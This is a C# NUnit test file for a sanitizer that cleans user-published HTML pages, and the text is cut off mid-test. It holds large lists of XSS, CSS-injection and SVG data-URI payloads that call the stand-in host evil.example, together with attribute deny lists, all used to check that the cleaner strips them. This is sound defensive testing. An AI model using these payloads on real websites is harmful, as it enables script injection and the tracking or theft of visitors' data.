#nullable enable

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.Linq;
using System.Net;
using System.Text;
using System.Text.RegularExpressions;
using AngleSharp.Dom;
using AngleSharp.Html.Parser;
using NUnit.Framework;
using Odin.Services.PublicPage.FreePage;

namespace Odin.Services.Tests.PublicPage;

/// <summary>
/// What may be in a published free page is asserted on the page as parsed again, against lists of its own: anything the
/// cleaner lets through that isn't in them fails, also what no attack here thought of.
/// </summary>
public class FreePageCleanerTests
{
    private const string Domain = "frodo.dotyou.cloud";
    private const string Files = "/api/v2/drives/ec83345a-f6a7-47d4-404e-f8b0f8844caa/files/11111111-1111-1111-1111-111111111111/payload/";
    private const string Cow = Files + "file0001";
    private const string Font = Files + "file0002";
    private const string Spaced = Files + "file0003";
    private const string Evil = "evil.example";

    private static readonly FreePageFiles PageFiles = new(new Dictionary<string, string>
    {
        ["images/cow.jpg"] = Cow,
        ["fonts/hand.woff2"] = Font,
        ["images/red barn.jpg"] = Spaced
    });

    private static readonly HashSet<string> AllowedElements = Words(
        "html head meta title link style body main header footer nav section article aside address hgroup search div span " +
        "p h1 h2 h3 h4 h5 h6 br hr wbr pre blockquote a em strong b i u s del ins mark small sub sup abbr cite code kbd " +
        "samp var q dfn time data bdi bdo ruby rt rp ul ol menu li dl dt dd figure figcaption picture source img details " +
        "summary table caption colgroup col thead tbody tfoot tr th td " +
        "svg g switch defs symbol use path rect circle ellipse line polyline polygon text tspan textpath image desc " +
        "lineargradient radialgradient stop pattern clippath mask marker filter feblend fecolormatrix fecomponenttransfer " +
        "fecomposite feconvolvematrix fediffuselighting fedisplacementmap fedistantlight fedropshadow feflood fefunca " +
        "fefuncb fefuncg fefuncr fegaussianblur feimage femerge femergenode femorphology feoffset fepointlight " +
        "fespecularlighting fespotlight fetile feturbulence");

    // Attributes that name an address, and so are looked into; any other that isn't harmless by its name fails below
    private static readonly HashSet<string> AddressAttributes = Words("href xlink:href src srcset style");

    private static readonly HashSet<string> BarredAttributes = Words(
        "action formaction background poster data code codebase cite longdesc profile usemap ping srcdoc manifest classid " +
        "archive lowsrc dynsrc http-equiv integrity nonce is slot popover download from to by attributename begin autofocus " +
        "contenteditable referrerpolicy crossorigin xml:base base requiredextensions");

    //
    // Attacks: whatever an address or a script can be written in
    //

    private static readonly (string Name, string Html)[] Attacks =
    [
        ("script", $"<script src='https://{Evil}/a.js'></script><script>fetch('https://{Evil}')</script>"),
        ("script in mixed case", $"<ScRiPt>fetch('https://{Evil}')</sCrIpT >"),
        ("script never closed", $"<p>x<script>fetch('https://{Evil}')"),
        ("script split by a script", $"<scr<script>ipt>fetch('https://{Evil}')</scr</script>ipt>"),
        ("script with a slash", $"<script/x src=//{Evil}></script/>"),
        ("script in an svg", $"<svg><script href='https://{Evil}/a.js'/><script>fetch('https://{Evil}')</script></svg>"),
        ("handlers", $"<body onload=\"fetch('https://{Evil}')\"><img src=x onerror=\"fetch('//{Evil}')\"><p OnClick='x' onpointerenter=x>t</p>"),
        ("handler after a slash", $"<svg/onload=fetch('//{Evil}')><img/src=x/onerror=fetch('//{Evil}')>"),
        ("handler in broken quotes", $"<img \"\"\"><img src=\"x\" title='a\"b' onerror=\"fetch('//{Evil}')\"'>"),
        ("handler with a newline in its name", "<img src=x on\nerror=alert(1) on\0error=alert(1)>"),
        ("details handler", $"<details open ontoggle=\"fetch('//{Evil}')\"><summary>x</summary></details>"),
        ("animate", $"<svg><animate onbegin='x' attributeName=href to='https://{Evil}'/><set attributeName=href to='//{Evil}'/><a><animate attributeName=href values='javascript:alert(1)'/><text>x</text></a></svg>"),
        ("frames", $"<iframe src='https://{Evil}'></iframe><iframe srcdoc=\"&lt;img src='https://{Evil}'>\"></iframe><frameset><frame src=//{Evil}></frameset>"),
        ("plugins", $"<object data='https://{Evil}'><img src='//{Evil}'></object><embed src='//{Evil}'><applet code='//{Evil}'></applet>"),
        ("meta refresh and cookie", $"<meta http-equiv=refresh content='0;url=https://{Evil}'><meta http-equiv='Set-Cookie' content='a=1'><META HTTP-EQUIV=Content-Security-Policy content=x>"),
        ("meta by two names", $"<meta name=viewport http-equiv=refresh content='0;url=https://{Evil}'>"),
        ("base", $"<base href='https://{Evil}/'><img src='x.gif'>"),
        ("links in the head", $"<link rel=stylesheet href='//{Evil}'><link rel='preload prefetch' as=image href='//{Evil}'><link rel=icon href='//{Evil}'><link rel=dns-prefetch href='//{Evil}'><link rel='canonical stylesheet' href='https://{Evil}'><link rel=manifest href='//{Evil}'>"),
        ("canonical that is script", "<link rel=canonical href='javascript:alert(1)'>"),
        ("forms", $"<form action='https://{Evil}'><input name=a value=1 formaction='//{Evil}'><input type=image src='//{Evil}'><button formaction='//{Evil}'>go</button><textarea><img src=//{Evil}></textarea><select><option>x</option></select></form><isindex action=//{Evil}>"),
        ("media", $"<video src='//{Evil}' poster='//{Evil}'><source src='//{Evil}'><track src='//{Evil}'></video><audio src='//{Evil}'></audio><bgsound src='//{Evil}'>"),
        ("pictures of others", $"<img src='https://{Evil}/p.gif'><img src='//{Evil}'><img src=' \t\nhttps://{Evil}'><img src='\\\\{Evil}'><img src='/api/v2/secret'><img src='../images/cow.jpg'><img src='data:image/svg+xml,<svg/>'><img lowsrc='//{Evil}' dynsrc='//{Evil}' longdesc='//{Evil}'>"),
        ("srcset", $"<img srcset='https://{Evil} 1x, images/cow.jpg 2x, //{Evil},images/cow.jpg'><picture><source srcset='//{Evil}' media='(min-width:1px)'><source src='//{Evil}'><img src='images/cow.jpg'></picture>"),
        ("srcset that hides a comma", $"<img srcset=',,, https://{Evil}/a,b 1x (, //{Evil} 2x) , images/cow.jpg'>"),
        ("legacy addresses", $"<table background='//{Evil}'><tr><td background='//{Evil}'>x</table><body background='//{Evil}'><q cite='//{Evil}'>x</q><blockquote cite='//{Evil}'>x</blockquote><del cite='//{Evil}'>x</del>"),
        ("script links", "<a href='javascript:alert(1)'>a</a><a href=' JaVaScRiPt:alert(1)'>a</a><a href='java\tscr\nipt:alert(1)'>a</a><a href='&#106;avascript:alert(1)'>a</a><a href='&#x6A&#x61vascript:alert(1)'>a</a><a href='javascript&colon;alert(1)'>a</a><a href='java&Tab;script:alert(1)'>a</a><a href='\u0001javascript:alert(1)'>a</a><a href='vbscript:x'>a</a><a href='data:text/html,<script>alert(1)</script>'>a</a><a href='blob:x'>a</a><a href='view-source:x'>a</a><a href='filesystem:x'>a</a><a href='file:///etc/passwd'>a</a>"),
        ("link extras", $"<a href='/posts' ping='//{Evil}' target=foo rel=opener download onclick=x>a</a><area href='javascript:x'><map><area href='//{Evil}'></map>"),
        ("svg addresses", $"<svg><image href='https://{Evil}'/><image xlink:href='//{Evil}'/><use href='//{Evil}#a'/><use xlink:href='data:image/svg+xml,<svg id=x/>#x'/><feImage href='//{Evil}'/><filter><feImage xlink:href='//{Evil}'/></filter><pattern href='//{Evil}#x'/><linearGradient xlink:href='//{Evil}#x'/><textPath href='//{Evil}#x'/><a href='javascript:alert(1)'><text>x</text></a><a xlink:href='javascript:alert(1)'><text>x</text></a><image href='images/cow.jpg'/></svg>"),
        ("svg looks", $"<svg><path fill='url(https://{Evil}#a)' stroke='url(//{Evil})' filter='URL(//{Evil})' clip-path=\"url('//{Evil}')\" mask='\\75 rl(//{Evil})' marker-start='url&#40;//{Evil}&#41;' marker-mid='url&lpar;//{Evil}&rpar;' marker-end='u/**/rl(//{Evil})' cursor='url(//{Evil})'/></svg>"),
        ("svg foreign object", $"<svg><foreignObject><iframe src='//{Evil}'></iframe><p onclick=x>x</p></foreignObject><handler>x</handler><metadata><img src='//{Evil}'></metadata></svg>"),
        ("svg desc and title hold no html", $"<svg><desc><img src='//{Evil}' onerror=x></desc><title><img src='//{Evil}' onerror=x></title></svg>"),
        ("html inside an svg", $"<svg><p><style><img src='//{Evil}' onerror=x></style></p><div>x</div><b>y</b></svg>"),
        ("math", $"<math href='javascript:x'><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=//{Evil} onerror=alert(1)&gt;\"></table></mtext></math><maction actiontype='statusline#//{Evil}'>x</maction>"),
        ("template", $"<template><img src='//{Evil}'><script>x</script></template><template shadowrootmode=open><style>@import '//{Evil}';</style></template>"),
        ("noscript", $"<noscript><p title=\"</noscript><img src='//{Evil}' onerror=alert(1)>\"></noscript>"),
        ("raw text elements", $"<xmp><img src='//{Evil}'></xmp><noembed><img src='//{Evil}'></noembed><noframes><img src='//{Evil}'></noframes><listing><img src='//{Evil}'></listing><plaintext><img src='//{Evil}'>"),
        ("style that closes itself", $"<style>a{{content:'</style><img src=//{Evil} onerror=alert(1)>'}}</style>"),
        ("style with an escaped end", $"<style>a{{content:'\\3c/style><img src=//{Evil} onerror=alert(1)>'}} b{{content:'<\\/style><img src=//{Evil}>'}}</style>"),
        ("style in an svg", $"<svg><style>&lt;/style>&lt;img src='//{Evil}' onerror=x></style><style><![CDATA[a{{background:url(//{Evil})}}]]></style><style>a{{background:&#117;rl(//{Evil})}}</style><style>a{{content:\"&lt;/style&gt;&lt;img src=//{Evil}>\"}}</style></svg>"),
        ("style around a comment", $"<style><!--</style><img src='//{Evil}' onerror=x>--></style><!--><img src='//{Evil}' onerror=x>--><!--- ><img src='//{Evil}'> --!><img src='//{Evil}'>"),
        ("svg style around a tag", $"<svg></p><style><a title=\"</style><img src='//{Evil}' onerror=alert(1)>\"></style></svg>"),
        ("title that closes itself", $"<title>a</title/><img src='//{Evil}' onerror=x><title><p title=\"</title><img src='//{Evil}' onerror=x>\"></title>"),
        ("attributes with tags in them", $"<p title='\"><img src=//{Evil} onerror=x>' class='</style><script>x</script>' id='-->'>x</p>"),
        ("processing instructions", $"<?xml-stylesheet href='//{Evil}'?><![CDATA[<img src='//{Evil}'>]]><!DOCTYPE html SYSTEM '//{Evil}'><!ENTITY x SYSTEM '//{Evil}'>"),
        ("names that aren't names", $"<im\0g src='//{Evil}'><img\u00a0src='//{Evil}' x><a\"b src='//{Evil}'>x</a><x:script src='//{Evil}'>x</x:script><custom-element src='//{Evil}'>x</custom-element>"),
        ("open graph addresses", $"<meta property='og:image' content='https://{Evil}/p.png'><meta property='og:video' content='//{Evil}'><meta property='og:url' content='javascript:x'><meta name='twitter:image' content='//{Evil}'><meta name='msapplication-config' content='//{Evil}'>")
    ];

    [TestCaseSource(nameof(AttackNames))]
    public void NoAttackIsLeft(string name)
    {
        var page = Clean(Attacks.Single(a => a.Name == name).Html);
        AssertOnlyWhatIsAllowed(page);

        AssertCleansToItself(page);
    }

    /// <summary>All of them in one document: what one leaves open runs into the next</summary>
    [Test]
    public void NoAttackIsLeftWhenTheyAreMixed()
    {
        for (var start = 0; start < Attacks.Length; start++)
        {
            var html = string.Join("\n", Attacks.Skip(start).Concat(Attacks.Take(start)).Select(a => a.Html));
            var result = FreePageCleaner.Clean(html, PageFiles, Domain);
            if (result.Html != null)
            {
                AssertOnlyWhatIsAllowed(result.Html);
            }
        }
    }

    private static IEnumerable<string> AttackNames() => Attacks.Select(a => a.Name);

    // Each must leave nothing of the address, wherever the CSS stands
    private static readonly string[] CssAttacks =
    [
        $"@import url(//{Evil});", $"@import '//{Evil}';", $"@IMPORT \"//{Evil}\" screen;", $"@\\69mport '//{Evil}';", $"@im/**/port '//{Evil}';",
        $"@charset 'x';@import '//{Evil}';", $"@import '//{Evil}'", $"@namespace url(//{Evil});", $"@layer a;@import url(//{Evil}) layer(a);",
        $"@document url(//{Evil}){{a{{color:red}}}}", $"@-moz-document url-prefix(//{Evil}){{a{{color:red}}}}", $"@font-feature-values '//{Evil}'{{a{{b:1}}}}",
        $"a{{background:url(//{Evil})}}", $"a{{background:url( '//{Evil}' )}}", $"a{{background:URL(\"//{Evil}\")}}", $"a{{background:uRl(//{Evil}}}",
        $"a{{background:\\75 rl(//{Evil})}}", $"a{{background:\\000075rl(//{Evil})}}", $"a{{background:u\\72l(//{Evil})}}", $"a{{background:\\75\\72\\6c(//{Evil})}}",
        $"a{{background:url(\\2f\\2f {Evil})}}", $"a{{background:url(/\\/{Evil})}}", $"a{{background:url('/\\\n/{Evil}')}}", $"a{{background:url(ht\ttps://{Evil})}}",
        $"a{{background:url(//{Evil}) url(images/cow.jpg)}}", $"a{{background:url(images/cow.jpg),url(//{Evil})}}", $"a{{background:url('images/cow.jpg' src(//{Evil}))}}",
        $"a{{background:url('//{Evil}' crossorigin(anonymous))}}", $"a{{background:url(//{Evil}", $"a{{background:url('//{Evil}", $"a{{background:url('//{Evil}\n')}}",
        $"a{{background:src('//{Evil}')}}", $"a{{background:image('//{Evil}')}}", $"a{{background:-moz-image-rect(url(//{Evil}),0,0,0,0)}}", $"a{{background:element(#x) url(//{Evil})}}",
        $"a{{background:image-set('//{Evil}' 1x)}}", $"a{{background:IMAGE-SET(\"//{Evil}\" 1x, 'images/cow.jpg' 2x)}}", $"a{{background:-webkit-image-set(url(//{Evil}) 1x)}}",
        $"a{{background:image-set(url(images/cow.jpg) 1x, \"//{Evil}\" 2x)}}", $"a{{background:image-set((\"//{Evil}\") 1x)}}", $"a{{background:im\\61ge-set('//{Evil}' 1x)}}",
        $"a{{--x:'//{Evil}';--y:image-set('//{Evil}' 1x);background:image-set(var(--x) 1x)}}", $"a{{--x:url(//{Evil});background:var(--x)}}", $"a{{--x:{{background:url(//{Evil})}};color:red}}",
        $"a{{background:cross-fade(url(//{Evil}),url(images/cow.jpg),50%)}}", $"a{{background:-webkit-cross-fade(url(images/cow.jpg),url(//{Evil}),50%)}}",
        $"a{{list-style:url(//{Evil})}}", $"a{{cursor:url(//{Evil}),auto}}", $"a{{content:url(//{Evil})}}", $"a{{border-image:url(//{Evil}) 1}}", $"a{{mask:url(//{Evil})}}",
        $"a{{filter:url(//{Evil}#f)}}", $"a{{clip-path:url(//{Evil}#f)}}", $"a{{shape-outside:url(//{Evil})}}", $"a{{offset-path:url(//{Evil})}}", $"a{{fill:url(//{Evil})}}",
        $"a{{behavior:url(//{Evil})}}", $"a{{-moz-binding:url(//{Evil}#x)}}", $"a{{filter:progid:DXImageTransform.Microsoft.AlphaImageLoader(src='//{Evil}')}}", $"a{{width:expression(fetch('//{Evil}'))}}",
        $"@font-face{{font-family:q;src:url(//{Evil})}}", $"@font-face{{font-family:q;src:local(x),url(//{Evil}) format('woff2')}}", $"@font-face{{font-family:q;src:src('//{Evil}')}}",
        $"@property --x{{syntax:'<url>';inherits:false;initial-value:url(//{Evil})}}", $"@counter-style x{{symbols:url(//{Evil})}}", $"@page{{background:url(//{Evil})}}",
        $"@media print{{a{{background:url(//{Evil})}}}}", $"@media url(//{Evil}){{a{{color:red}}}}", $"@supports (background:url(//{Evil})){{a{{color:red}}}}", $"@keyframes k{{from{{background:url(//{Evil})}}}}",
        $"@function --f(){{result:url(//{Evil})}} a{{background:--f()}}", $"@unknown{{a{{background:url(//{Evil})}}}}", $"a{{@unknown url(//{Evil});color:red}}", $"a{{@nest b{{background:url(//{Evil})}}}}",
        $"a{{color:red;b:hover{{background:url(//{Evil})}}}}", $"a[title='//{Evil}'{{color:red}}", $"a:foo(url(//{Evil})){{color:red}}", $"url(//{Evil}){{color:red}}",
        $"a{{color:red}}}} b{{background:url(//{Evil})}}", $"a{{color:(red;}} b{{background:url(//{Evil})}}", $"{{}}{{background:url(//{Evil})}}", $"a{{/*}}*/background:url(//{Evil})}}", $"a{{/*/background:url(//{Evil})}}",
        $"<!-- a{{background:url(//{Evil})}} -->", $"a{{background:url(//{Evil})!important}}", $"a{{background:url(data:text/html,//{Evil})}}", $"a{{background:url(' data:text/html;image/png,//{Evil}')}}",
        // a string ended by its line, and a url() with a quote too many: what follows is CSS again
        $"a{{content:'x\n;background:url(//{Evil}) ;color:'red'}}", $"a{{content:\"x\r}} b{{background:url(//{Evil})}} c{{content:\"y\"}}", $"a{{content:'x\f}} @import '//{Evil}';", $"a{{content:'x\\\n';background:url(//{Evil})}}",
        $"a{{background:url(images/cow.jpg'),url(//{Evil})}}", $"a{{background:url('images/cow.jpg''),url(//{Evil})}}", $"a{{background:url(images/\"cow.jpg) , url(//{Evil})}}", $"a{{background:url('images/cow.jpg\n'),url(//{Evil})}}",
        $"a{{background:url('images/cow.jpg'x),url(//{Evil})}}", $"a{{background:url(images/cow.jpg'x;y:url(//{Evil})}} b{{c:url(//{Evil})}}", $"a{{background:url(( ) url(//{Evil})}}",
        // a < that is escaped, written again
        $"a{{background:url(\\3c/style>\\3cimg src=//{Evil}>)}}", $"a{{background:url('data:image/png,\\3c/style>\\3cimg src=//{Evil}>')}}", $"a{{background:url(data:image/png,\\3c/style\\3e\\3cimg\\20src=//{Evil}\\3e)}}",
        $"a{{b:\\3c/style>}}", $".\\3c\\/style\\>\\3c img{{color:red}}", $"a{{--\\3c/style>\\3cimg:1}}", $"@media \\3c/style>{{}}", $"a{{b:1\\3c/style>}}", $"a{{b:#\\3c/style>}}",
        $"a{{background:u\0rl(//{Evil})}}", $"a{{\u0001background\u0001:url(//{Evil})}}", $"a{{background:url(//{Evil})\\9}}", $"a{{*background:url(//{Evil})}}", $"a{{_background:url(//{Evil})}}"
    ];

    /// <summary>A browser leaves out the declaration or rule it doesn't know, and nothing after it</summary>
    [TestCase("a{color:red;background:src('x');margin:0}", "a{color:red;background:/**/dropped();margin:0}")]
    [TestCase("a{background:src(')',[)],calc(1px)) red}", "a{background:/**/dropped() red}")]
    [TestCase("@import 'x';a{color:red}", "@dropped \"x\";a{color:red}")]
    [TestCase("a{b:c/`*d*/}", "a{b:c//**/dropped()*d*/}")]
    [TestCase("a{b:image-set(var(--x) 1x,type('t') 'images/cow.jpg')}", $"a{{b:image-set(/**/dropped() 1x,type(\"t\") url(\"{Cow}\"))}}")]
    [TestCase("#fff #\\31 23 #1e3 1\\65 m 2.5E-3px 50% U+26-7f", "#fff #\\31 23 #1e3 1em 2.5E-3px 50% U+26-7f")]
    [TestCase(".behavior{color:red}", ".behavior{color:red}")]
    [TestCase("a{b:c(d", "a{b:/**/dropped()")]
    [TestCase(".\\3c\\=`{color:red}", ".\\3c \\3d /**/dropped(){color:red}")]
    public void WhatIsDroppedFromCssLeavesTheRest(string css, string cleaned) =>
        Assert.That(Clean($"<style>{css}</style>"), Does.Contain($"<style>{cleaned}</style>"));

    //
    // An svg that a browser opens as a document of its own, as Firefox does with one named with a fragment
    //

    private const string SvgStart = "<svg xmlns='http://www.w3.org/2000/svg' xmlns:xlink='http://www.w3.org/1999/xlink'>";

    /// <summary>What an svg can load something with; each in a small svg with a filter, a mask and so on to be named</summary>
    private static readonly string[] SvgAttacks =
    [
        $"{SvgStart}<style>@import url(//{Evil});</style>", $"{SvgStart}<style>rect{{fill:red}}</style>", $"{SvgStart}<rect style='mask:url(//{Evil})'/>",
        $"{SvgStart}<rect style='mask:u\\72l(//{Evil})'/>", $"{SvgStart}<rect fill='url(//{Evil}#x)'/>", $"{SvgStart}<rect fill='&#117;rl(//{Evil}#x)'/>",
        $"{SvgStart}<image href='//{Evil}'/>", $"{SvgStart}<image xlink:href='//{Evil}'/>", $"{SvgStart}<use href='//{Evil}#x'/>", $"{SvgStart}<filter id='x'><feImage href='//{Evil}'/></filter>",
        $"{SvgStart}<image href='data:image/svg+xml,%3Csvg%3E'/>", $"{SvgStart}<rect style='mask:url(data:image/png;base64,iVBORw0KGgo=)'/>", $"{SvgStart}<a href='//{Evil}'><rect/></a>", $"{SvgStart}<rect onload='fetch(\"//{Evil}\")'/>", $"{SvgStart}<script>fetch('//{Evil}')</script>",
        $"{SvgStart}<script href='//{Evil}'/>", $"{SvgStart}<animate attributeName='href' to='//{Evil}'/>", $"{SvgStart}<foreignObject><img xmlns='http://www.w3.org/1999/xhtml' src='//{Evil}'/></foreignObject>",
        $"{SvgStart}<link xmlns='http://www.w3.org/1999/xhtml' rel='stylesheet' href='//{Evil}'/>", $"{SvgStart}<h:style xmlns:h='http://www.w3.org/1999/xhtml'>@import url(//{Evil})</h:style>",
        $"{SvgStart}<g xml:base='//{Evil}'/>", $"<?xml-stylesheet href='//{Evil}'?>{SvgStart}", $"<!DOCTYPE svg SYSTEM '//{Evil}'>{SvgStart}", $"<!DOCTYPE svg [<!ENTITY x SYSTEM '//{Evil}'>]>{SvgStart}<text>&x;</text>",
        $"<?xml version='1.0' encoding='utf-7'?>{SvgStart}<text>+ADw-style+AD4-@import url(//{Evil})</text>", $"{SvgStart}<rect>//{Evil}", $"{SvgStart}<b>//{Evil}</b>",
        $"<svg xmlns='//{Evil}'>", $"<html xmlns='http://www.w3.org/1999/xhtml'><img src='//{Evil}'/><svg></svg></html><svg>"
    ];

    [TestCaseSource(nameof(SvgAttacks))]
    public void AnSvgInAnAddressIsDroppedWhenItCouldLoadAnything(string start)
    {
        var svg = start + "<filter id='f'/></svg>";
        foreach (var type in new[] { "image/svg+xml", "image/svg+xml;charset=utf-8", "image/svg+xml;utf8", "IMAGE/SVG+XML", "image/svg+xml;charset=utf-16", "image/x+xml", "font/svg+xml" })
        {
            foreach (var address in new[]
                     {
                         $"data:{type},{Uri.EscapeDataString(svg)}", $"data:{type};base64,{Convert.ToBase64String(Encoding.UTF8.GetBytes(svg))}",
                         $"data:{type};base64,{Convert.ToBase64String(Encoding.UTF8.GetBytes(svg)).TrimEnd('=')}", $"data:{type};base64,{Uri.EscapeDataString(Convert.ToBase64String(Encoding.UTF8.GetBytes(svg)))}"
                     })
            {
                foreach (var fragment in new[] { "", "#f" })
                {
                    var css = string.Concat("background mask filter backdrop-filter clip-path offset-path fill stroke marker marker-end cursor list-style content --x"
                        .Split(' ').Select(p => $"{p}:url(\"{address}{fragment}\");"));
                    var page = Clean($"<style>p{{{css}}}</style><p style='{WebUtility.HtmlEncode(css)}'>x</p><img src=\"{WebUtility.HtmlEncode(address + fragment)}\">" +
                                     $"<svg><path filter='url(&quot;{WebUtility.HtmlEncode(address + fragment)}&quot;)'/><feImage href=\"{WebUtility.HtmlEncode(address + fragment)}\"/></svg>");
                    Assert.That(page, Does.Not.Contain("data:"));
                }
            }
        }
    }

    // a line drawn in CSS, as many pages have it
    private const string Line = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 1000 10' preserveAspectRatio='none'%3E%3Cpath d='M2 6C90 2 170 8 280 5' fill='none' stroke='%235d412b' stroke-width='3.500' vector-effect='non-scaling-stroke'/%3E%3C/svg%3E";
    private static readonly string Sign = "data:image/svg+xml;base64," + Convert.ToBase64String(Encoding.UTF8.GetBytes(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?><!-- drawn --><svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" xml:space=\"preserve\">" +
        "<defs><linearGradient id=\"g\"><stop offset=\"0\" stop-color=\"#fff\"/></linearGradient></defs><rect id=\"r\" fill=\"url(#g)\" style=\"opacity:.5\"/><use xlink:href=\"#r\"/></svg>"));

    private static IEnumerable<(string Address, string? Kept)> Addresses() =>
    [
        (Line, Line), (Sign, Sign), (Sign.TrimEnd('='), Sign.TrimEnd('=')), (Line.Replace("svg+xml,", "svg+xml;utf8,"), Line.Replace("svg+xml,", "svg+xml;utf8,")),
        ("data:image/png;base64,iVBORw0KGgo=", "data:image/png;base64,iVBORw0KGgo="), ("data:font/woff2;base64,d09GMg==", "data:font/woff2;base64,d09GMg=="),
        // no address that loads something keeps its fragment
        (Line + "#f", Line), (Sign + "#f", Sign), ("data:image/png;base64,iVBORw0KGgo=#f", "data:image/png;base64,iVBORw0KGgo="), ("images/cow.jpg#f", Cow), ("#f", "#f"),
        // what doesn't say what it is
        ("data:image/svg+xml;base64,%%%", null), ("data:image/svg+xml;base64,/w==", null), ("data:image/svg+xml,", null), ("data:image/svg+xml,plain", null), ("data:,x", null), ("data:text/css,a{}", null),
        ("data:image/svg+xml;charset=utf-7,%3Csvg xmlns='http://www.w3.org/2000/svg'/%3E", null), ("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' fill='#fff'/%3E", null)
    ];

    [TestCaseSource(nameof(Addresses))]
    public void AnAddressInCssIsKeptOrDropped((string Address, string? Kept) address) =>
        Assert.That(PageFiles.CssAddress(address.Address), Is.EqualTo(address.Kept));

    [Test]
    public void AnSvgThatIsDroppedIsInTheLog()
    {
        var result = FreePageCleaner.Clean("<style>a{filter:url(\"data:image/svg+xml,%3Csvg%3E#f\")}</style>", PageFiles, Domain);
        Assert.That(result.Dropped, Is.EqualTo(new[] { "css Url data:image/svg+xml,%3Csvg%3E#f" }));
    }

    [TestCaseSource(nameof(CssAttacks))]
    public void NoAddressIsLeftInCss(string css)
    {
        AssertCleansToItself(Clean($"<style>{css}</style><p>x</p>"));
        AssertOnlyWhatIsAllowed(Clean($"<style>{css}</style><p>x</p>"));
        AssertOnlyWhatIsAllowed(Clean($"<p>x</p><svg><style>{WebUtility.HtmlEncode(css)}</style></svg>"));
        AssertOnlyWhatIsAllowed(Clean($"<svg><style>{css}</style></svg>"));

        // the declarations alone, as a style attribute and as the look of a shape
        var block = css.IndexOf('{');
        var declarations = block < 0 ? css : css[(block + 1)..].TrimEnd('}');
        AssertOnlyWhatIsAllowed(Clean($"<p style=\"{WebUtility.HtmlEncode(declarations)}\">x</p>"));
        var value = declarations[(declarations.IndexOf(':') + 1)..];
        AssertOnlyWhatIsAllowed(Clean($"<svg><path fill=\"{WebUtility.HtmlEncode(value)}\"/></svg>"));
    }

    //
    // Documents that are broken, big or deep
    //

    [Test]
    public void ABrokenDocumentNeverThrows()
    {
        var random = new Random(2433);
        var pieces = Attacks.Select(a => a.Html).Concat(CssAttacks.Select(c => $"<style>{c}</style>")).ToArray();
        for (var i = 0; i < 2_000; i++)
        {
            var html = new StringBuilder();
            for (var piece = 0; piece < 4; piece++)
            {
                var text = pieces[random.Next(pieces.Length)];
                var from = random.Next(text.Length);
                html.Append(text, from, random.Next(text.Length - from));
            }

            var result = FreePageCleaner.Clean(html.ToString(), PageFiles, Domain);
            Assert.That(result.Html, Is.Not.Null, result.Problem);
            AssertOnlyWhatIsAllowed(result.Html!);
            AssertCleansToItself(result.Html!);
        }
    }

    [TestCase("<div>")]
    [TestCase("<p>a")]
    [TestCase("<li>a")]
    [TestCase("<b></i>")]
    [TestCase("<b><p>")]
    [TestCase("<b><i><u></b>")]
    [TestCase("<i><table>")]
    [TestCase("<svg><title/>")]
    [TestCase("<table><tr><td>")]
    [TestCase("<svg><g>")]
    [TestCase("<")]
    [TestCase("<!--")]
    [TestCase("&")]
    [TestCase("<a b=c ")]
    [TestCase("<img srcset='a,b ")]
    [TestCase("<style>a{")]
    [TestCase("<style>/*")]
    public void ABigDocumentIsDoneInTime(string piece) => AssertDoneInTime(string.Concat(Enumerable.Repeat(piece, 500_000 / piece.Length)));

    [TestCase("a{")]
    [TestCase("a{}")]
    [TestCase("b:c;")]
    [TestCase("@media{")]
    [TestCase("@layer a;")]
    [TestCase("(")]
    [TestCase("a{b:c(")]
    [TestCase("a{b:url(")]
    [TestCase("\\")]
    [TestCase("'\n")]
    public void BigCssIsDoneInTime(string piece)
    {
        var css = string.Concat(Enumerable.Repeat(piece, 480_000 / piece.Length));
        AssertDoneInTime($"<style>{css}</style>");
        AssertDoneInTime($"<style>a{{{css}</style>");
        AssertDoneInTime($"<p style=\"{css}\">x</p>");
    }

    private static void AssertDoneInTime(string html)
    {
        var watch = Stopwatch.StartNew();
        var result = FreePageCleaner.Clean(html, PageFiles, Domain);
        TestContext.Out.WriteLine($"{watch.ElapsedMilliseconds} ms: {result.Problem ?? $"{result.Html!.Length} characters"}");
        Assert.That(watch.Elapsed, Is.LessThan(TimeSpan.FromSeconds(10)));
        Assert.That(result.Html == null, Is.EqualTo(result.Problem != null));
    }

    /// <summary>Short names become long addresses</summary>
    [Test]
    public void APageThatGrowsOverWhatCanBeStoredIsRefused()
    {
        var files = new FreePageFiles(new Dictionary<string, string> { ["a"] = Cow });
        var grown = FreePageCleaner.Clean(string.Concat(Enumerable.Repeat("<img src=a>", 40_000)), files, Domain);
        Assert.That(grown.Html, Is.Null);
        Assert.That(grown.Problem, Does.Contain("finished page"));
    }

    //
    // What a page keeps
    //

    [Test]
    public void ARichPageKeepsItsLook()
    {
        const string html = """
            <!DOCTYPE html>
            <html lang="da" class="no-js">
            <head>
            <meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
            <title>Green &amp; Meadow</title>
            <style>
            /* colours */
            :root { --paper: #f6f1e4; --ink: rgb(40 30 20 / 90%); --photo: url("images/cow.jpg") }
            @font-face { font-family: "Hand"; src: url(fonts/hand.woff2) format("woff2"), local('Comic Sans MS'); font-display: swap }
            body { font: 1rem/1.5 "Hand", serif; background: var(--paper) url(data:image/png;base64,iVBORw0KGgo=) repeat }
            h1::before { content: "\201C"; background: url('./images/cow.jpg') center / cover no-repeat }
            .sign { clip-path: url(#torn); filter: drop-shadow(0 2px 4px rgba(0,0,0,.3)); width: calc(100% - 2 * var(--gap, 1em)) }
            .md\:row > a:not([href^="http"]):hover, li:nth-child(2n + 1) { transform: translate(-50%, -.5em) rotate(3deg) !important }
            .hero { background-image: image-set(url("images/cow.jpg") 1x, "images/cow.jpg" 2x) }
            @media (min-width: 40em) and (400px <= width < 900px) { .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(12rem, 1fr)); grid-area: a / b } }
            @supports (display: grid) { .a { color: red; & .b { color: blue } &:hover { color: green } } }
            @keyframes sway { from { rotate: -1deg } 50% { rotate: 1deg } to { rotate: -1deg } }
            </style>
            </head>
            <body class="farm">
            <header><nav aria-label="Menu"><a href="#prices">Priser</a> <a href="/posts" hreflang="da">Nyt</a></nav></header>
            <main>
            <h1 id="top">Køer &hellip; &copy; 2026</h1>
